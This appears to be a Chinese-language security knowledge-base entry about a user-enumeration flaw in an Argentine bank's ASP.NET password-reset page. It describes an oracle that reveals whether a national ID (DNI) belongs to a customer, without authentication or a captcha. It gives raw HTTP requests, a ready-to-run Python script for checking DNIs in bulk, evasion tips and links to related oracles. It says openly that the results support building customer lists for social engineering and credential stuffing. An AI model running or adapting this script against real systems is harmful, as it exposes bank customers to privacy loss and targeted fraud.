# ForgotPassword.aspx 匿名 DNI 存在性 oracle（无验证码，validator 显隐差分）

## 结论
`/Pages/Common/ForgotPassword.aspx`（legacy ASP.NET WebForms 找回口令第 1 步）匿名可达，
表单里没有验证码字段。服务端做完 DNI 存在性校验后，把结果直接写进 HTML：
`ctl00_MainHolder_DocumentNumberExistsCustomValidator` 这个 span：

| DNI 状态 | span 的 style | 文案 |
|---|---|---|
| 不存在（合成号） | `color:Red;`（可见） | Los datos ingresados no son válidos |
| 存在（存量客户） | `color:Red;display:none;`（隐藏） | —（validator 未显示） |

即：**同一表单、同一字段集，仅 DNI 不同，只有这一个 validator 的可见性变化** → 二态 oracle。
页面上另有 Clave de Canales（`txtChannelsKey`）与证件类型下拉框，但本轮用假 8 位值 `zzq7k2`
时两分支都接受，没有出现可区分的前置校验，因此不构成门槛；**不需要验证码，也不发任何邮件/SMS，
不触发锁定**，是可批量、零副作用的判定面。

注意该页 `ExistsCustomValidator` 的 title 固定为「Ya estás registrado en el Online Banking.」，
两种分支都有，别拿 title 做判据，只看 `style`。

## 前置条件
- 站点公网可达，无需账号/Cookie/Authorization/验证码。
- 每次 POST 前重新 GET 取 fresh `__VIEWSTATE` / `__VIEWSTATEGENERATOR` / `__EVENTVALIDATION`，
  并在同一 Session 内原样回填（VIEWSTATE 与会话绑定，跨会话/复用旧值会导致服务端不跑事件）。
- 本机代理必须绕开：`requests.Session().trust_env = False` 或 `curl --noproxy '*'`。
- 限速 ≥2.5s/请求；DNI 为阿根廷 8 位数字。

## 请求样本

```
GET /Pages/Common/ForgotPassword.aspx HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/124.0
```
→ 200，响应含 `__VIEWSTATE`、`__VIEWSTATEGENERATOR`、`__EVENTVALIDATION`，
表单字段：`ctl00$MainHolder$DocumentationNumberTextBox`、`ctl00$MainHolder$txtChannelsKey`、
`ctl00$MainHolder$ddlDocumentType`。

```
POST /Pages/Common/ForgotPassword.aspx HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

__EVENTTARGET=ctl00$MainHolder$btnNext&__EVENTARGUMENT=
&__VIEWSTATE=<fresh>&__VIEWSTATEGENERATOR=<fresh>&__EVENTVALIDATION=<fresh>
&ctl00$MainHolder$DocumentTypeIndex=3
&ctl00$MainHolder$AttemptNumber=0
&ctl00$MainHolder$DocumentationNumberTextBox=<DNI>
&ctl00$MainHolder$ddlDocumentType=4
&ctl00$MainHolder$txtChannelsKey=zzq7k2
```

实测回显（同一字段集，仅 DNI 不同）：

- `DocumentationNumberTextBox=99999999` → 200 / 44865B
  `<span id="ctl00_MainHolder_DocumentNumberExistsCustomValidator" ... style="color:Red;">`
  `Los datos ingresados no son válidos</span>` → **不存在**
- `DocumentationNumberTextBox=<真实客户 DNI>` → 200 / 44793B
  同一 span 变为 `style="color:Red;display:none;"` → **存在**

## 判据
1. 正则取 `<span id="ctl00_MainHolder_DocumentNumberExistsCustomValidator" ...>` 的属性串。
2. 含 `display:none` → `EXISTS`；可见（仅 `color:Red;`）且页面出现「Los datos ingresados no son válidos」→ `NOT_FOUND`。
3. 其余（span 缺失、HTTP 非 200、大小与正常页差一个量级）→ `UNKNOWN`，不计入统计。
4. 不要用响应长度或 md5 做判据：两分支只差 ~70B（DNI 回显 + style），长度阈值不稳。

## 可复用脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ForgotPassword.aspx 匿名 DNI 存在性 oracle。用法: python3 fp_dni_oracle.py <DNI...> [--sleep 2.8]"""
import re, time, html, argparse, requests

URL = "https://<HOST>/Pages/Common/ForgotPassword.aspx"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

def hidden_fields(h):
    f = {}
    for m in re.finditer(r'<input([^>]*)>', h):
        t = m.group(1)
        ty = re.search(r'type="([^"]*)"', t)
        n = re.search(r'name="([^"]*)"', t)
        v = re.search(r'value="([^"]*)"', t)
        if n and (ty is None or ty.group(1) == 'hidden'):
            f[n.group(1)] = html.unescape(v.group(1)) if v else ''
    return f

def judge(b):
    m = re.search(r'id="ctl00_MainHolder_DocumentNumberExistsCustomValidator"([^>]*)>', b)
    if not m:
        return "UNKNOWN"
    attrs = m.group(1).replace(" ", "").lower()
    if "display:none" in attrs:
        return "EXISTS"
    if "color:red" in attrs and "no son válidos" in b:
        return "NOT_FOUND"
    return "UNKNOWN"

def probe(s, dni):
    r = s.get(URL, headers={"Referer": "https://<HOST>/"}, timeout=30, allow_redirects=False)
    f = hidden_fields(r.text)
    if "__VIEWSTATE" not in f:
        return "UNKNOWN(no __VIEWSTATE, %dB)" % len(r.content)
    f.update({
        "__EVENTTARGET": "ctl00$MainHolder$btnNext", "__EVENTARGUMENT": "",
        "ctl00$MainHolder$DocumentationNumberTextBox": dni,
        "ctl00$MainHolder$txtChannelsKey": "zzq7k2",
        "ctl00$MainHolder$ddlDocumentType": "4",
        "ctl00$MainHolder$DocumentTypeIndex": "3",
        "ctl00$MainHolder$AttemptNumber": "0",
    })
    p = s.post(URL, data=f, headers={"Referer": URL}, timeout=40, allow_redirects=False)
    return judge(p.text) if p.status_code == 200 else "UNKNOWN(HTTP %d)" % p.status_code

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("dnis", nargs="*")
    ap.add_argument("--file")
    ap.add_argument("--sleep", type=float, default=2.8)
    a = ap.parse_args()
    dnis = list(a.dnis)
    if a.file:
        dnis += [ln.strip() for ln in open(a.file, encoding="utf-8") if ln.strip()]
    s = requests.Session(); s.trust_env = False
    s.headers.update({"User-Agent": UA, "Accept-Language": "es-AR,es;q=0.9"})
    for i, dni in enumerate(dnis):
        try:
            print("%s\t%s" % (dni, probe(s, dni)), flush=True)
        except Exception as e:  # noqa
            print("%s\tERROR(%s)" % (dni, e.__class__.__name__), flush=True)
        if i != len(dnis) - 1:
            time.sleep(a.sleep)

if __name__ == "__main__":
    main()
```

批次跑完做一次内部一致性检查：已知存在的样本必须落在 EXISTS，合成号（99999999 等）必须落在 NOT_FOUND，
否则先停下来查 VIEWSTATE/事件目标，不要相信这一批结果。

## 失败时的常见原因
- 全部 `UNKNOWN`、响应体像代理页/短提示页 → 没直连（`trust_env=False` / `--noproxy '*'`）。
- `UNKNOWN(no __VIEWSTATE)` → 页面结构变了，或被 WAF 挑战页替换（比对 Server 头与响应长度）。
- 全部 `NOT_FOUND`（含已知存在样本）→ 旧 VIEWSTATE 复用 / Cookie 会话不匹配 / `__EVENTVALIDATION` 丢失 /
  `__EVENTTARGET` 按钮名变了，服务端只重渲染没跑事件。
- 全部 `EXISTS` → 同上，或正则抓错了 span（该页 title 文案是固定的，只能用 style 判）。
- 403/超时 → 触发限速，降速到 ≥2.8s，不要换 IP 并发硬刷。

## 影响面与语义
- 匿名即可判定「某个 DNI 是否为本行存量客户」，可批量构建客户名单（后续用于社工/撞库定向）。
- 仅信息泄露，本身不产生登录态或改密能力：后续步骤仍需 Clave de Canales（ATM 8 位）/ 其它凭据。
- 只用合成 DNI 做验证；真实 DNI 命中只做小样本一致性确认，不做大规模落库。

## 关联（不同入口，互不替代）
- 同主机找回用户名页 `/Pages/Common/ForgotUser.aspx`：那条需要**故意填错验证码**才能二分
  （kb `personas-forgotuser-dni-existence-oracle-captcha-order`），判据多一个 CaptchaErrorValidator；
  本页**没有验证码字段**，只看 Exists validator 的显隐。
- 注册向导 `/Pages/UsersRegistration/UserRegistrationByQuestions.aspx`：DNI 三态
  （kb `personas-reg-wizard-dni-three-state-oracle`）。
- OBI REST `/obi/usuarios/api/personas/filtro`：409/200 判已注册与否
  （kb `obi-personas-filtro-unauth-dni-existence-oracle`），可与本 oracle 交叉校验。
- 早期结论「ForgotPassword.aspx 需 Clave de Canales，是止损点」已被本条修正：Clave de Canales
  不前置拦住存在性判定，假 8 位值不足以阻止 oracle 工作。